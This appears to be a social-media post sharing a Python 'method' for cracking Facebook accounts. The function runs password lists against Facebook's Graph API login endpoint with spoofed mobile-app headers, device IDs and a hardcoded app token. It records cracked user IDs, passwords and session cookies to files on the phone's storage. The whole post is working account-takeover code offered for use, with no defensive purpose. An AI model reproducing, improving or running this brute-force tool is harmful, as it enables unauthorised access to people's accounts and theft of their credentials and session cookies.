@followers #hilights #fypageシ #termux
Method 👇👇
def __M1__(ids, passlist):
    global loop, oks, cps
    try:
        sys.stdout.write(f'\r\r\033[1;92m[ALINUR] {loop} {len(oks)}|\033[1;91m{len(cps)} ')
        sys.stdout.flush()
        for pas in passlist:
            accees_token = '350685531728|62f8ce9f74b12f84c123cc23437a4a32'
            random_seed = random.Random()
            data = {
                'adid': str(uuid.uuid4()),
                'format': 'json',
                'device_id': str(uuid.uuid4()),
                'email': ids,
                'password': pas,
                'generate_analytics_claims': '1',
                'community_id': '',
                'cpl': 'true',
                'try_num': '1',
                'family_device_id': str(uuid.uuid4()),
                'credentials_type': 'password',
                'source': 'login',
                'error_detail_type': 'button_with_disabled',
                'enroll_misauth': 'false',
                'generate_session_cookies': '1',
                'generate_machine_id': '1',
                'currently_logged_in_userid': '0',
                'locale': 'en_GB',
                'client_country_code': 'GB',
                'fb_api_req_friendly_name': 'authenticate',
                'api_key': '62f8ce9f74b12f84c123cc23437a4a32',
                'access_token': accees_token}
            headers = {
                'User-Agent': '[FBAN/Orca-Android;FBAV/248.0.0.7.127;FBPN/com.facebook.orca;FBLC/pl_PL;FBBV/194293860;FBCR/PLAY;FBMF/LGE;FBBD/lge;FBDV/LG-M250;FBSV/7.0;FBCA/armeabi-v7a:armeabi;FBDM/{density=2.0,width=720,height=1193};FB_FW/1;] FBBK/1',
                'Accept-Encoding': 'gzip, deflate',
                'Connection': 'Keep-Alive',
                'Content-Type': 'application/x-www-form-urlencoded',
                'Host': 'graph.facebook.com',
                'X-FB-Net-HNI': str(random.randint(20000, 40000)),
                'X-FB-SIM-HNI': str(random.randint(20000, 40000)),
                'Authorization': 'OAuth 350685531728|62f8ce9f74b12f84c123cc23437a4a32',
                'X-FB-Connection-Type': 'MOBILE.LTE',
                'X-Tigon-Is-Retry': 'False',
                'x-fb-session-id': 'nid=jiZ+yNNBgbwC;pid=Main;tid=132;nc=1;fc=0;bc=0;cid=62f8ce9f74b12f84c123cc23437a4a32',
                'x-fb-device-group': '5120',
                'X-FB-Friendly-Name': 'ViewerReactionsMutation',
                'X-FB-Request-Analytics-Tags': 'graphservice',
                'X-FB-HTTP-Engine': 'Liger',
                'X-FB-Client-IP': 'True',
                'X-FB-Server-Cluster': 'True',
                'x-fb-connection-token': '62f8ce9f74b12f84c123cc23437a4a32'}
            url = 'https://graph.facebook.com/auth/login'
            po = requests.post(url, data=data, headers=headers).json()
            if 'session_key' in po:
                uid = po['uid']
                coki = ";".join(i['name'] + '=' + i['value'] for i in po['session_cookies'])
                print(f'\r\r\x1b[38;5;46m[ALINUR-OK] {str(uid)} | {pas} ')
                print(f'\r\r\x1b[38;5;46m[COOKIE] > {coki} ')
                open('/sdcard/RNDM-OK.txt', 'a').write(uid+"|"+pas+"|"+coki+"\n")
                oks.append(str(uid))
                break
            elif 'www.facebook.com' in po.get('error', {}).get('message', ''):
                uid = po['error']['error_data']['uid']
                print(f'\r\r\033[1;91m[ALINUR-CP] {str(uid)} | {pas} ')
                open('/sdcard/RNDM-CP.txt', 'a').write(uid+"|"+pas)
                cps.append(str(uid))
                break

        loop += 1
    except:
        pass
